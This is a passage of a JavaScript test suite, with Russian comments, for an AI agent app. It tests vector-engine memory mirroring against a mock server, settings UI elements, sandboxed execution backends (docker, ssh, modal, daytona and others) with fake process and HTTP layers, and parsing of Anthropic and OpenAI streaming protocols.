    const dead = new ve.VectorEngine({ getConfig: () => ({ ...uCfg, baseUrl: 'http://127.0.0.1:1', enabled: true, timeoutMs: 2000, profileId: 'p1' }), getEmbedder: () => fakeEmb });
    assert.deepEqual(await dead.search('x', 2), []);
    assert.ok(dead.status().lastError);
  } finally {
    await new Promise((r) => srv.close(r));
  }
});

test('vector-engine: интеграция с памятью — зеркалирование, гибридный поиск, удаление и синхронизация', async () => {
  const ve = require('../src/vector-engine');
  const { Memory } = require('../src/memory');
  const dir = tmp('vector-mem');
  const store = new Map();
  const calls = { deletes: 0, searches: 0 };
  const readBody = async (req) => { const chunks = []; for await (const c of req) chunks.push(c); const raw = Buffer.concat(chunks).toString('utf8'); try { return raw ? JSON.parse(raw) : {}; } catch { return {}; } };
  const srv = http.createServer(async (req, res) => {
    const u = new URL(req.url, 'http://x');
    const send = (code, obj) => { res.writeHead(code, { 'Content-Type': 'application/json' }); res.end(JSON.stringify(obj)); };
    if (u.pathname === '/collections/ferst_memory' && req.method === 'GET') return send(200, { result: { name: 'ferst_memory' } });
    if (u.pathname === '/collections/ferst_memory/points' && req.method === 'PUT') {
      const b = await readBody(req);
      for (const pt of b.points || []) store.set(pt.id, pt);
      return send(200, { result: { status: 'ok' } });
    }
    if (u.pathname === '/collections/ferst_memory/points/search' && req.method === 'POST') {
      const b = await readBody(req); calls.searches++;
      const prof = b.filter && b.filter.must && b.filter.must[0] && b.filter.must[0].match && b.filter.must[0].match.value;
      const list = [...store.values()].filter((pt) => !prof || pt.payload.profile === prof).map((pt) => ({ id: pt.id, score: 0.88, payload: pt.payload }));
      return send(200, { result: list });
    }
    if (u.pathname === '/collections/ferst_memory/points/delete' && req.method === 'POST') {
      const b = await readBody(req); calls.deletes++;
      for (const id of b.points || []) store.delete(id);
      return send(200, { result: { status: 'ok' } });
    }
    send(404, {});
  });
  await new Promise((r) => srv.listen(0, '127.0.0.1', r));
  const base = 'http://127.0.0.1:' + srv.address().port;
  try {
    const mem = new Memory(dir);
    await mem.init();
    const cfg = ve.mergeVectorEngineConfig({ enabled: true, type: 'qdrant', baseUrl: base, collection: 'ferst_memory' }, {});
    mem.embedder = null; // локальная семантика выключена — внешний движок использует свой эмбеддер
    mem.vectorEngine = new ve.VectorEngine({
      getConfig: () => ({ ...cfg, profileId: 'prof1' }),
      getEmbedder: () => ({ available: () => true, embed: async (texts) => texts.map(() => [1, 0, 0]) }),
    });
    assert.equal(mem.semanticStatus().vectorEngine.enabled, true);
    // 1) Факт: запись в SQLite + зеркалирование во внешний движок
    const f = mem.upsertFact({ subject: 'Пользователь', attribute: 'любит', value: 'кошек' });
    await mem._vectorChain;
    assert.ok(store.size >= 1, 'факт должен попасть во внешний движок');
    let factPoint = [...store.values()].find((pt) => pt.payload.kind === 'fact');
    assert.ok(factPoint && factPoint.payload.profile === 'prof1' && factPoint.payload.heading.includes('Пользователь'));
    // 2) Заметка и саммари тоже зеркалируются
    await mem.writeNote({ title: 'Заметка', content: 'Квантовая память INFINITY-AGENT хранит заметки и факты.' });
    await mem._vectorChain;
    assert.ok([...store.values()].some((pt) => pt.payload.kind === 'memory' || pt.payload.file === 'memory/MEMORY.md'), 'чанки заметок должны зеркалироваться');
    const before = store.size;
    mem.saveSummary({ level: 'topic', title: 'Тема квантов', content: 'Саммари про квантовую память' });
    await mem._vectorChain;
    assert.ok(store.size > before && [...store.values()].some((pt) => pt.payload.kind === 'summary'));
    // 3) Внешний движок используется в searchHybrid дополнительно к встроенной памяти
    const factLocal = await mem.searchHybrid('кошек', 5);
    assert.ok(factLocal.length >= 1);
    const extOnlyId = '00000000-0000-4000-8000-000000000001';
    store.set(extOnlyId, { id: extOnlyId, payload: { profile: 'prof1', entity: 'ext', ref: 'ext-1', kind: 'memory', file: 'external.md', heading: 'Внешняя заметка', snippet: 'Квантовые вычисления снаружи', text: 'Квантовые вычисления снаружи', ts: Date.now() } });
    const res = await mem.searchHybrid('кошек', 8, {});
    assert.ok(calls.searches >= 1);
    const extRes = await mem.searchHybrid('внешний запрос', 8, { kinds: ['notes'] });
    assert.ok(extRes.some((r) => r.heading === 'Внешняя заметка' && String(r.via || '').includes('ext')), 'результат из внешнего движка должен попадать в поиск памяти');
    assert.ok(res.some((r) => r.factId === f.fact.id && String(r.via || '').includes('ext')), 'совпадение локального и внешнего результата объединяется');
    assert.equal(res.filter((r) => r.factId === f.fact.id).length, 1, 'дубликат факта не должен появляться дважды');
    // 4) Отзыв факта удаляет точку во внешнем движке
    mem.upsertFact({ subject: 'Пользователь', attribute: 'любит', retract: true });
    await mem._vectorChain;
    assert.ok(calls.deletes >= 1);
    assert.ok(![...store.values()].some((pt) => pt.payload.kind === 'fact' && pt.payload.ref === String(f.fact.id)), 'отозванный факт удаляется из внешнего движка');
    // 5) Полная синхронизация текущей памяти
    store.clear();
    const synced = await mem.syncVectorMemory();
    assert.equal(synced.ok, true);
    assert.ok(synced.synced >= 2 && store.size === synced.synced);
    assert.ok([...store.values()].some((pt) => pt.payload.kind === 'summary'));
    assert.ok(mem.semanticStatus().vectorEngine.lastSyncResult && mem.semanticStatus().vectorEngine.lastSyncResult.ok === true);
    // 6) Недоступный внешний сервис не ломает встроенную память
    mem.vectorEngine = new ve.VectorEngine({
      getConfig: () => ({ ...cfg, baseUrl: 'http://127.0.0.1:1', timeoutMs: 2000, profileId: 'prof1' }),
      getEmbedder: () => ({ available: () => true, embed: async (texts) => texts.map(() => [1, 0, 0]) }),
    });
    const fallback = await mem.searchHybrid('квантовая память', 5);
    assert.ok(Array.isArray(fallback) && fallback.length >= 1, 'локальный поиск работает при недоступном внешнем движке');
    // 7) Выключенный движок не используется
    const extOff = mem.semanticStatus().vectorEngine;
    assert.ok(extOff.lastError);
    mem.close();
  } finally {
    await new Promise((r) => srv.close(r));
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('vector-engine UI: настройки стороннего векторного движка и ключ эмбеддера', () => {
  const html = fs.readFileSync(path.join(ROOT, 'public', 'index.html'), 'utf8');
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const css = fs.readFileSync(path.join(ROOT, 'public', 'style.css'), 'utf8');
  const srv = fs.readFileSync(path.join(ROOT, 'server.js'), 'utf8');
  const memSrc = fs.readFileSync(path.join(ROOT, 'src', 'memory.js'), 'utf8');
  const veSrc = fs.readFileSync(path.join(ROOT, 'src', 'vector-engine.js'), 'utf8');
  for (const id of [
    'id="setEmbeddingsApiKey"', 'id="btnEmbeddingsClearKey"',
    'id="setVectorEngineEnabled"', 'id="setVectorEngineType"', 'id="setVectorEngineBaseUrl"',
    'id="setVectorEngineApiKey"', 'id="btnVectorEngineClearKey"', 'id="setVectorEngineCollection"',
    'id="setVectorEngineApiPath"', 'id="setVectorEngineNamespace"', 'id="setVectorEngineSyncWrites"',
    'id="setVectorEngineUseInSearch"', 'id="btnVectorEngineTest"', 'id="btnVectorEngineSync"', 'id="vectorEngineInfo"',
    'id="btnVectorEngineType"', 'id="vectorEngineTypeMenu"', 'id="vectorEngineTypeValue"',
  ]) assert.ok(html.includes(id), 'в index.html нет ' + id);
  assert.ok(html.includes('for="setVectorEngineEnabled"'), 'заголовок-переключатель должен кликаться как label');
  assert.ok(html.includes('data-vector-engine-type="custom"') && html.includes('data-vector-engine-type="qdrant"') && html.includes('data-vector-engine-type="pinecone"'));
  assert.ok(html.includes('Qdrant') && html.includes('Chroma') && html.includes('Weaviate') && html.includes('Pinecone'));
  assert.ok(html.includes('INFINITY-AGENT Vector HTTP') && html.includes('встроенная память') || html.includes('Встроенная память'));
  assert.ok(app.includes('function loadVectorEngineSettingsUi(') && app.includes('function collectVectorEngineSettingsUi('));
  assert.ok(app.includes('function syncVectorEngineTypeUi(') && app.includes('function loadVectorEngineStatusUi('));
  assert.ok(app.includes('function syncVectorEngineTypePicker(') && app.includes('function setVectorEngineTypePickerOpen(') && app.includes('function pickVectorEngineType('));
  assert.ok(app.includes("closest('[data-vector-engine-type]')") && app.includes("setVectorEngineTypePickerOpen("));
  assert.ok(css.includes('.ferst-select-menu') && css.includes('.ferst-select-btn') && css.includes('.ferst-select-opt.active') && css.includes('.vector-type-native'));
  assert.ok(app.includes("fetch('/api/vector-engine/status'") && app.includes("fetch('/api/vector-engine/test'") && app.includes("fetch('/api/vector-engine/sync'"));
  assert.ok(app.includes('vectorEngine, pricing') && app.includes('noAutoSync: true'));
  assert.ok(srv.includes("pathname === '/api/vector-engine/status'") && srv.includes("pathname === '/api/vector-engine/test'") && srv.includes("pathname === '/api/vector-engine/sync'"));
  assert.ok(srv.includes('ctx.memory.vectorEngine = ctx.vectorEngine') && srv.includes("'vectorEngine'") && srv.includes('mergeVectorEngineConfig(body.vectorEngine, settings.vectorEngine)'));
  assert.ok(srv.includes('publicVectorEngineConfig(settings.vectorEngine)') && srv.includes('noAutoSync'));
  assert.ok(memSrc.includes('this.vectorEngine = null') && memSrc.includes('async _externalCandidates(') && memSrc.includes('syncVectorMemory()'));
  assert.ok(memSrc.includes("via.includes('ext')") && memSrc.includes('_vectorMirrorEntity('));
  assert.ok(veSrc.includes('class VectorEngine') && veSrc.includes("case 'qdrant'") === false && veSrc.includes("cfg.type === 'qdrant'") && veSrc.includes("cfg.type === 'chroma'") && veSrc.includes("cfg.type === 'pinecone'"));
  assert.ok(veSrc.includes('publicVectorEngineConfig') && veSrc.includes('pointId('));
});

test('execution: адаптеры изоляции исполнения (local/docker/ssh/modal/daytona/singularity)', async () => {
  const { EventEmitter } = require('events');
  const {
    ExecutionManager, normalizeExecutionConfig, publicExecutionConfig, mergeExecutionConfig,
    buildDockerArgs, buildSingularityArgs, buildSshArgs, BACKENDS,
  } = require('../src/execution');
  const dir = tmp('exec');
  try {
    assert.deepEqual(BACKENDS, ['local', 'docker', 'ssh', 'modal', 'daytona', 'singularity']);
    const def = normalizeExecutionConfig({});
    assert.equal(def.backend, 'local');
    assert.equal(def.docker.image, 'node:22-bookworm');
    assert.equal(def.ssh.port, 22);
    assert.equal(def.modal.mountWorkspace, true);
    assert.equal(def.daytona.createIfMissing, true);
    assert.equal(def.singularity.bindWorkspace, true);

    // Секреты: маскируются наружу, пустое поле сохраняет прежний секрет, clearTokenSecret очищает
    const merged = mergeExecutionConfig({ backend: 'modal', modal: { tokenId: 'ak-1', tokenSecret: 'super-secret-1234' }, daytona: { apiKey: 'dt-secret-9876' } }, def);
    assert.equal(merged.backend, 'modal');
    assert.equal(merged.modal.tokenSecret, 'super-secret-1234');
    const pub = publicExecutionConfig(merged);
    assert.equal(pub.modal.tokenSecret, '');
    assert.equal(pub.modal.hasTokenSecret, true);
    assert.equal(pub.modal.tokenSecretHint, '••••1234');
    assert.equal(pub.daytona.apiKey, '');
    assert.equal(pub.daytona.hasApiKey, true);
    const kept = mergeExecutionConfig({ backend: 'modal', modal: { tokenSecret: '', appName: 'my-app' } }, merged);
    assert.equal(kept.modal.tokenSecret, 'super-secret-1234', 'пустой секрет не затирает сохранённый');
    assert.equal(kept.modal.appName, 'my-app');
    const cleared = mergeExecutionConfig({ modal: { clearTokenSecret: true } }, merged);
    assert.equal(cleared.modal.tokenSecret, '', 'clearTokenSecret очищает секрет');
    assert.equal(cleared.daytona.apiKey, 'dt-secret-9876', 'другие секреты не тронуты');

    // Аргументы docker: монтирование рабочей папки, сеть, тома, env, workdir, extraArgs
    const dArgs = buildDockerArgs({ docker: { image: 'node:22', network: 'none', volumes: 'data:/data:ro', env: 'A=1;B=2', extraArgs: '--memory 1g --cpus 2', workdir: '/workspace' } }, { root: dir, relCwd: 'sub/dir', command: 'ls -la' });
    assert.equal(dArgs[0], 'run');
    assert.ok(dArgs.includes('--rm'));
    assert.ok(dArgs.includes('-v') && dArgs.includes(dir + ':/workspace'));
    assert.ok(dArgs.includes('--network') && dArgs[dArgs.indexOf('--network') + 1] === 'none');
    assert.ok(dArgs.includes(path.join(dir, 'data') + ':/data:ro'));
    assert.ok(dArgs.includes('A=1') && dArgs.includes('B=2'));
    assert.ok(dArgs.includes('-w') && dArgs[dArgs.indexOf('-w') + 1] === '/workspace/sub/dir');
    assert.ok(dArgs.includes('--memory') && dArgs.includes('1g'));
    assert.deepEqual(dArgs.slice(-4), ['node:22', 'sh', '-lc', 'ls -la']);

    // Singularity и SSH аргументы
    const sArgs = buildSingularityArgs({ singularity: { image: 'docker://python:3.12', fakeroot: true, writableTmpfs: true, workdir: '/ws' } }, { root: dir, relCwd: 'a', command: 'pwd' });
    assert.equal(sArgs[0], 'exec');
    assert.ok(sArgs.includes('--bind') && sArgs.includes(dir + ':/ws'));
    assert.ok(sArgs.includes('--fakeroot') && sArgs.includes('--writable-tmpfs'));
    assert.ok(sArgs.includes('--pwd') && sArgs[sArgs.indexOf('--pwd') + 1] === '/ws/a');
    assert.deepEqual(sArgs.slice(-4), ['docker://python:3.12', 'sh', '-lc', 'pwd']);
    const sshArgs = buildSshArgs({ ssh: { host: 'example.com', user: 'dev', port: 2222, keyPath: '/keys/id', remoteDir: '/srv/app', strictHostKey: true, extraArgs: '-4' } }, { relCwd: 'src', command: 'ls' });
    assert.ok(sshArgs.includes('BatchMode=yes') && sshArgs.includes('StrictHostKeyChecking=yes'));
    assert.ok(sshArgs.includes('-p') && sshArgs[sshArgs.indexOf('-p') + 1] === '2222');
    assert.ok(sshArgs.includes('-i') && sshArgs[sshArgs.indexOf('-i') + 1] === '/keys/id');
    assert.ok(sshArgs.includes('dev@example.com'));
    assert.equal(sshArgs[sshArgs.length - 1], "cd '/srv/app/src' && ls");
    assert.throws(() => buildSshArgs({ ssh: { host: '' } }, { command: 'ls' }), /SSH-хост/i);

    // Локальный backend: реальный echo
    const localMgr = new ExecutionManager({ getConfig: () => ({ backend: 'local' }), getRoot: () => dir });
    const lr = await localMgr.exec({ command: 'echo ferst-local-ok', timeout: 10000, root: dir });
    assert.equal(lr.code, 0);
    assert.match(lr.stdout, /ferst-local-ok/);
    const lt = await localMgr.test({ timeout: 10000, root: dir });
    assert.equal(lt.ok, true);
    assert.equal(lt.backend, 'local');

    // Фейковый процесс для docker/ssh/modal
    const spawnCalls = [];
    const mkFakeSpawn = (stdout) => (cmd, args, opts) => {
      spawnCalls.push({ cmd, args, opts });
      const child = new EventEmitter();
      child.stdout = new EventEmitter();
      child.stderr = new EventEmitter();
      child.kill = () => {};
      setImmediate(() => {
        if (stdout) child.stdout.emit('data', Buffer.from(stdout));
        child.emit('close', 0, null);
      });
      return child;
    };
    const dockerMgr = new ExecutionManager({ getConfig: () => ({ backend: 'docker', docker: { image: 'alpine:3', extraArgs: '--memory 64m' } }), getRoot: () => dir, spawnImpl: mkFakeSpawn('docker-output') });
    const dr = await dockerMgr.exec({ command: 'echo hi', cwd: 'sub', timeout: 5000, root: dir });
    assert.equal(dr.code, 0);
    assert.equal(dr.stdout.trim(), 'docker-output');
    assert.equal(dr.backend, 'docker');
    assert.equal(spawnCalls[0].cmd, 'docker');
    assert.ok(spawnCalls[0].args.includes('alpine:3'));
    assert.ok(spawnCalls[0].args.includes('--memory'));
    assert.equal(dr.backendInfo.image, 'alpine:3');

    const sshMgr = new ExecutionManager({ getConfig: () => ({ backend: 'ssh', ssh: { host: 'h1', user: 'u1', remoteDir: '/work' } }), getRoot: () => dir, spawnImpl: mkFakeSpawn('ssh-output') });
    const sr = await sshMgr.exec({ command: 'uname', timeout: 5000, root: dir });
    assert.equal(sr.code, 0);
    assert.equal(sr.backend, 'ssh');
    assert.equal(spawnCalls[1].cmd, 'ssh');
    assert.equal(spawnCalls[1].args[spawnCalls[1].args.length - 1], "cd '/work' && uname");

    const modalMgr = new ExecutionManager({
      getConfig: () => ({ backend: 'modal', modal: { command: 'modal', tokenId: 'tid', tokenSecret: 'tsec', appName: 'myapp', image: 'python:3.12-slim', mountWorkspace: true } }),
      getRoot: () => dir, spawnImpl: mkFakeSpawn('__FERST_MODAL_RESULT__' + JSON.stringify({ code: 0, stdout: 'modal-output', stderr: '' }) + '__FERST_MODAL_RESULT_END__'),
    });
    const mr = await modalMgr.exec({ command: 'echo in-modal', timeout: 5000, root: dir });
    assert.equal(mr.code, 0);
    assert.equal(mr.stdout, 'modal-output');
    assert.equal(mr.backend, 'modal');
    assert.equal(spawnCalls[2].cmd, 'modal');
    assert.ok(spawnCalls[2].args.includes('run') && spawnCalls[2].args.some((a) => String(a).endsWith('modal_exec.py')));
    assert.equal(spawnCalls[2].opts.env.MODAL_TOKEN_ID, 'tid');
    assert.equal(spawnCalls[2].opts.env.MODAL_TOKEN_SECRET, 'tsec');

    // Daytona: mock HTTP API (создание песочницы, выполнение, удаление)
    const fetchCalls = [];
    const fakeFetch = async (url, init = {}) => {
      fetchCalls.push({ url, method: init.method, body: init.body ? JSON.parse(init.body) : null, auth: init.headers && init.headers.Authorization });
      const u = String(url);
      if (u.endsWith('/sandbox') && init.method === 'POST') return new Response(JSON.stringify({ id: 'sb-42' }), { status: 200, headers: { 'content-type': 'application/json' } });
      if (u.includes('/toolbox/sb-42/')) return new Response(JSON.stringify({ exitCode: 0, stdout: 'daytona-output', stderr: '' }), { status: 200, headers: { 'content-type': 'application/json' } });
      if (u.endsWith('/sandbox/sb-42') && init.method === 'DELETE') return new Response(JSON.stringify({ ok: true }), { status: 200, headers: { 'content-type': 'application/json' } });
      return new Response(JSON.stringify({ error: 'not found' }), { status: 404, headers: { 'content-type': 'application/json' } });
    };
    const dayMgr = new ExecutionManager({
      getConfig: () => ({ backend: 'daytona', daytona: { baseUrl: 'https://day.example/api', apiKey: 'day-key', language: 'python', createIfMissing: true, deleteAfter: true, workdir: '/workspace' } }),
      getRoot: () => dir, fetchImpl: fakeFetch,
    });
    const dayr = await dayMgr.exec({ command: 'python app.py', cwd: 'proj', timeout: 5000, root: dir });
    assert.equal(dayr.code, 0);
    assert.equal(dayr.stdout, 'daytona-output');
    assert.equal(dayr.backend, 'daytona');
    assert.equal(dayr.backendInfo.sandboxId, 'sb-42');
    assert.equal(dayr.backendInfo.created, true);
    assert.equal(fetchCalls[0].url, 'https://day.example/api/sandbox');
    assert.equal(fetchCalls[0].auth, 'Bearer day-key');
    assert.equal(fetchCalls[1].body.cwd, '/workspace/proj');
    assert.equal(fetchCalls[2].method, 'DELETE');
    assert.equal(fetchCalls[2].url, 'https://day.example/api/sandbox/sb-42');

    // status(): маскирование и информация о backend
    const st = modalMgr.status();
    assert.equal(st.backend, 'modal');
    assert.equal(st.config.modal.tokenSecret, '');
    assert.equal(st.config.modal.hasTokenSecret, true);
    assert.match(st.note, /modal/i);

    // Интеграция с run_command через ToolRegistry и ctx.execution
    const { ToolRegistry } = require('../src/tools');
    const { PermissionManager } = require('../src/permissions');
    const settings = { permissions: { mode: 'auto', rules: [] }, workspace: dir };
    const reg = new ToolRegistry({ root: dir, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }), execution: dockerMgr });
    await reg.init();
    const rc = await reg.execute('run_command', JSON.stringify({ command: 'echo через-докер' }));
    assert.equal(rc.ok, true);
    assert.match(rc.result, /backend: docker/);
    assert.match(rc.result, /docker-output/);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('engine: протоколы Anthropic Messages, OpenAI Responses (Codex), prompt caching и модели', async () => {
  const http = require('http');
  const captured = [];
  const srv = http.createServer((req, res) => {
    let body = '';
    req.on('data', (d) => { body += d; });
    req.on('end', () => {
      let j = null; try { j = JSON.parse(body || '{}'); } catch { j = null; }
      captured.push({ url: req.url, headers: req.headers, body: j });
      if (req.url === '/v1/messages' && j && j.stream) {
        res.writeHead(200, { 'Content-Type': 'text/event-stream' });
        const ev = (type, data) => res.write('event: ' + type + '\n' + 'data: ' + JSON.stringify({ type, ...data }) + '\n\n');
        ev('message_start', { message: { id: 'msg_1', usage: { input_tokens: 12, cache_read_input_tokens: 3, cache_creation_input_tokens: 2 } } });
        ev('content_block_start', { index: 0, content_block: { type: 'thinking', thinking: '' } });
        ev('content_block_delta', { index: 0, delta: { type: 'thinking_delta', thinking: 'Рассуждаю' } });
        ev('content_block_stop', { index: 0 });
        ev('content_block_start', { index: 1, content_block: { type: 'text', text: '' } });
        ev('content_block_delta', { index: 1, delta: { type: 'text_delta', text: 'Привет' } });
        ev('content_block_delta', { index: 1, delta: { type: 'text_delta', text: ' из Anthropic' } });
        ev('content_block_stop', { index: 1 });
        ev('content_block_start', { index: 2, content_block: { type: 'tool_use', id: 'toolu_1', name: 'calc', input: {} } });
        ev('content_block_delta', { index: 2, delta: { type: 'input_json_delta', partial_json: '{"expression":"2' } });
        ev('content_block_delta', { index: 2, delta: { type: 'input_json_delta', partial_json: '+2"}' } });
        ev('content_block_stop', { index: 2 });
        ev('message_delta', { delta: { stop_reason: 'tool_use' }, usage: { output_tokens: 7 } });
        ev('message_stop', {});
        res.end();
        return;
      }
      if (req.url === '/v1/messages' && j && !j.stream) {
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ content: [{ type: 'text', text: 'JSON-ответ' }], stop_reason: 'end_turn', usage: { input_tokens: 5, output_tokens: 2 } }));
        return;
      }
      if (req.url === '/v1/responses') {
        res.writeHead(200, { 'Content-Type': 'text/event-stream' });
        const ev = (data) => res.write('data: ' + JSON.stringify(data) + '\n\n');
        ev({ type: 'response.created', response: { id: 'resp_1' } });
        ev({ type: 'response.reasoning_summary_text.delta', item_id: 'rs_1', delta: 'Думаю' });
        ev({ type: 'response.output_item.added', output_index: 0, item: { id: 'fc_1', type: 'function_call', call_id: 'call_1', name: 'calc', arguments: '' } });
        ev({ type: 'response.function_call_arguments.delta', item_id: 'fc_1', output_index: 0, delta: '{"expression":' });
        ev({ type: 'response.function_call_arguments.delta', item_id: 'fc_1', output_index: 0, delta: '"3*3"}' });
        ev({ type: 'response.output_text.delta', output_index: 1, delta: 'Ответ 9' });
        ev({ type: 'response.completed', response: { id: 'resp_1', status: 'completed', usage: { input_tokens: 20, output_tokens: 4, total_tokens: 24, input_tokens_details: { cached_tokens: 8 }, output_tokens_details: { reasoning_tokens: 2 } }, output: [] } });
        res.end();
        return;
      }
      if (req.url === '/v1/chat/completions') {
        res.writeHead(200, { 'Content-Type': 'text/event-stream' });
        res.write('data: ' + JSON.stringify({ choices: [{ delta: { content: 'ok' }, finish_reason: 'stop' }] }) + '\n\n');
        res.write('data: [DONE]\n\n');
        res.end();
        return;
      }
      res.writeHead(404, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ error: 'not found' }));
    });
  });
  await new Promise((r) => srv.listen(0, '127.0.0.1', r));
  const port = srv.address().port;
  try {
    // Anthropic streaming + prompt caching
    const ant = new Engine({ baseUrl: 'http://127.0.0.1:' + port, model: 'claude-sonnet-4-5', protocol: 'anthropic', apiKey: 'sk-ant-test', promptCaching: true });
    const deltas = [];
    const ar = await ant.chat({
      messages: [
        { role: 'system', content: 'Системный промпт' },
        { role: 'user', content: 'Сколько 2+2?' },
        { role: 'assistant', content: 'Сейчас посчитаю', tool_calls: [{ id: 'toolu_0', type: 'function', function: { name: 'calc', arguments: '{"expression":"2+2"}' } }] },
        { role: 'tool', tool_call_id: 'toolu_0', content: '4' },
      ],
      tools: [{ type: 'function', function: { name: 'calc', description: 'Калькулятор', parameters: { type: 'object', properties: { expression: { type: 'string' } } } } }],
      onDelta: (d) => deltas.push(d),
    });
    assert.equal(ar.content, 'Привет из Anthropic');
    assert.equal(ar.reasoning, 'Рассуждаю');
    assert.equal(ar.tool_calls.length, 1);
    assert.equal(ar.tool_calls[0].id, 'toolu_1');
    assert.equal(ar.tool_calls[0].function.name, 'calc');
    assert.equal(ar.tool_calls[0].function.arguments, '{"expression":"2+2"}');
    assert.equal(ar.finish_reason, 'tool_calls');
    assert.equal(ar.protocol, 'anthropic');
    assert.equal(ar.usage.prompt_tokens, 17, 'input + cache creation + cache read');
    assert.equal(ar.usage.completion_tokens, 7);
    assert.equal(ar.usage.prompt_tokens_details.cached_tokens, 3);
    assert.ok(deltas.some((d) => d.type === 'content' && d.text === 'Привет'));
    assert.ok(deltas.some((d) => d.type === 'reasoning' && d.text === 'Рассуждаю'));
    const antReq = captured.find((c) => c.url === '/v1/messages' && c.body && c.body.stream);
    assert.ok(antReq, 'запрос к /v1/messages отправлен');
    assert.equal(antReq.headers['x-api-key'], 'sk-ant-test');
    assert.equal(antReq.headers['anthropic-version'], '2023-06-01');
    assert.equal(antReq.headers.authorization, undefined, 'Anthropic не использует Bearer');
    assert.equal(antReq.body.model, 'claude-sonnet-4-5');
    assert.ok(Array.isArray(antReq.body.system) && antReq.body.system[0].text === 'Системный промпт');
    assert.equal(antReq.body.system[antReq.body.system.length - 1].cache_control.type, 'ephemeral');
    assert.equal(antReq.body.tools[0].input_schema.type, 'object');
    assert.equal(antReq.body.tools[0].cache_control.type, 'ephemeral');
    // tool_result и tool_use преобразованы в Anthropic-блоки
    const toolUseMsg = antReq.body.messages.find((m) => m.role === 'assistant' && Array.isArray(m.content) && m.content.some((b) => b.type === 'tool_use'));
    assert.ok(toolUseMsg && toolUseMsg.content.some((b) => b.type === 'tool_use' && b.name === 'calc'));
    const toolResMsg = antReq.body.messages.find((m) => m.role === 'user' && Array.isArray(m.content) && m.content.some((b) => b.type === 'tool_result'));
    assert.ok(toolResMsg && toolResMsg.content.some((b) => b.type === 'tool_result' && b.tool_use_id === 'toolu_0' && b.content[0].text === '4'));

    // Anthropic без stream (JSON-ответ)
    const antJson = new Engine({ baseUrl: 'http://127.0.0.1:' + port, model: 'claude-haiku', protocol: 'anthropic', apiKey: 'k' });
    const origFetch = global.fetch;
    let forced = false;
    global.fetch = async (url, init) => {
      if (!forced && String(url).endsWith('/v1/messages')) {
        forced = true;
        return { ok: true, status: 200, headers: new Map([['content-type', 'application/json']]), text: async () => '', json: async () => ({ content: [{ type: 'text', text: 'JSON-ответ' }], stop_reason: 'end_turn', usage: { input_tokens: 5, output_tokens: 2 } }) };
      }
      return origFetch(url, init);
    };
    try {
      const jr = await antJson.chat({ messages: [{ role: 'system', content: 'Sys' }, { role: 'user', content: 'hi' }] });
      assert.equal(jr.content, 'JSON-ответ');
      assert.equal(jr.finish_reason, 'stop');
    } finally { global.fetch = origFetch; }

    // OpenAI Responses API (Codex)
    const resp = new Engine({ baseUrl: 'http://127.0.0.1:' + port, model: 'gpt-5-codex', protocol: 'responses', apiKey: 'sk-resp', promptCaching: true, reasoningEffort: 'high' });
    const rdel = [];
    const rr = await resp.chat({
      messages: [
        { role: 'system', content: 'Ты Codex' },
        { role: 'user', content: 'Сколько 3*3?' },
        { role: 'assistant', content: null, tool_calls: [{ id: 'call_0', type: 'function', function: { name: 'calc', arguments: '{"expression":"3*3"}' } }] },
        { role: 'tool', tool_call_id: 'call_0', content: '9' },
      ],
      tools: [{ type: 'function', function: { name: 'calc', description: 'Калькулятор', parameters: { type: 'object', properties: {} } } }],
      onDelta: (d) => rdel.push(d),
    });
    assert.equal(rr.content, 'Ответ 9');
    assert.equal(rr.reasoning, 'Думаю');
    assert.equal(rr.tool_calls.length, 1);
    assert.equal(rr.tool_calls[0].id, 'call_1');
    assert.equal(rr.tool_calls[0].function.name, 'calc');
    assert.equal(rr.tool_calls[0].function.arguments, '{"expression":"3*3"}');
    assert.equal(rr.finish_reason, 'stop');
    assert.equal(rr.protocol, 'responses');
    assert.equal(rr.usage.prompt_tokens, 20);
    assert.equal(rr.usage.completion_tokens, 4);
    assert.equal(rr.usage.prompt_tokens_details.cached_tokens, 8);
    assert.equal(rr.usage.completion_tokens_details.reasoning_tokens, 2);
    assert.ok(rdel.some((d) => d.type === 'content' && d.text === 'Ответ 9'));
    assert.ok(rdel.some((d) => d.type === 'reasoning' && d.text === 'Думаю'));
    const respReq = captured.find((c) => c.url === '/v1/responses');
    assert.ok(respReq, 'запрос к /v1/responses отправлен');
    assert.equal(respReq.headers.authorization, 'Bearer sk-resp');
    assert.equal(respReq.body.model, 'gpt-5-codex');
    assert.equal(respReq.body.instructions, 'Ты Codex');
    assert.equal(respReq.body.stream, true);
    assert.ok(String(respReq.body.prompt_cache_key).startsWith('ferst-resp-'));
    assert.equal(respReq.body.reasoning.effort, 'high');
    assert.equal(respReq.body.tools[0].type, 'function');
    assert.equal(respReq.body.tools[0].name, 'calc');
    assert.ok(respReq.body.input.some((i) => i.type === 'function_call' && i.call_id === 'call_0' && i.name === 'calc'));
    assert.ok(respReq.body.input.some((i) => i.type === 'function_call_output' && i.call_id === 'call_0' && i.output === '9'));
    assert.ok(respReq.body.input.some((i) => i.role === 'user' && Array.isArray(i.content) && i.content[0].type === 'input_text'));

    // OpenAI-совместимый: prompt_cache_key при promptCaching и его отсутствие без него
    const oa = new Engine({ baseUrl: 'http://127.0.0.1:' + port, model: 'gpt-4o', promptCaching: true, apiKey: 'sk-oa' });
    const or = await oa.chat({ messages: [{ role: 'system', content: 'S' }, { role: 'user', content: 'U' }] });
    assert.equal(or.content, 'ok');
    const oaReq = captured.filter((c) => c.url === '/v1/chat/completions').pop();
    assert.ok(String(oaReq.body.prompt_cache_key).startsWith('ferst-chat-'));
    const oa2 = new Engine({ baseUrl: 'http://127.0.0.1:' + port, model: 'gpt-4o' });
    await oa2.chat({ messages: [{ role: 'user', content: 'U' }] });
    const oaReq2 = captured.filter((c) => c.url === '/v1/chat/completions').pop();
    assert.equal(oaReq2.body.prompt_cache_key, undefined);

    // Реестр моделей: protocol/promptCaching сохраняются, маскируются и обновляются без потери
    const mdir = tmp('models-proto');
    try {
      const store = new ModelStore(mdir);
      await store.init();
      const m1 = await store.add({ name: 'Claude', type: 'cloud', baseUrl: 'https://api.anthropic.com', model: 'claude-sonnet-4-5', protocol: 'anthropic', promptCaching: true, apiKey: 'sk-ant-1234' });
      assert.equal(m1.protocol, 'anthropic');
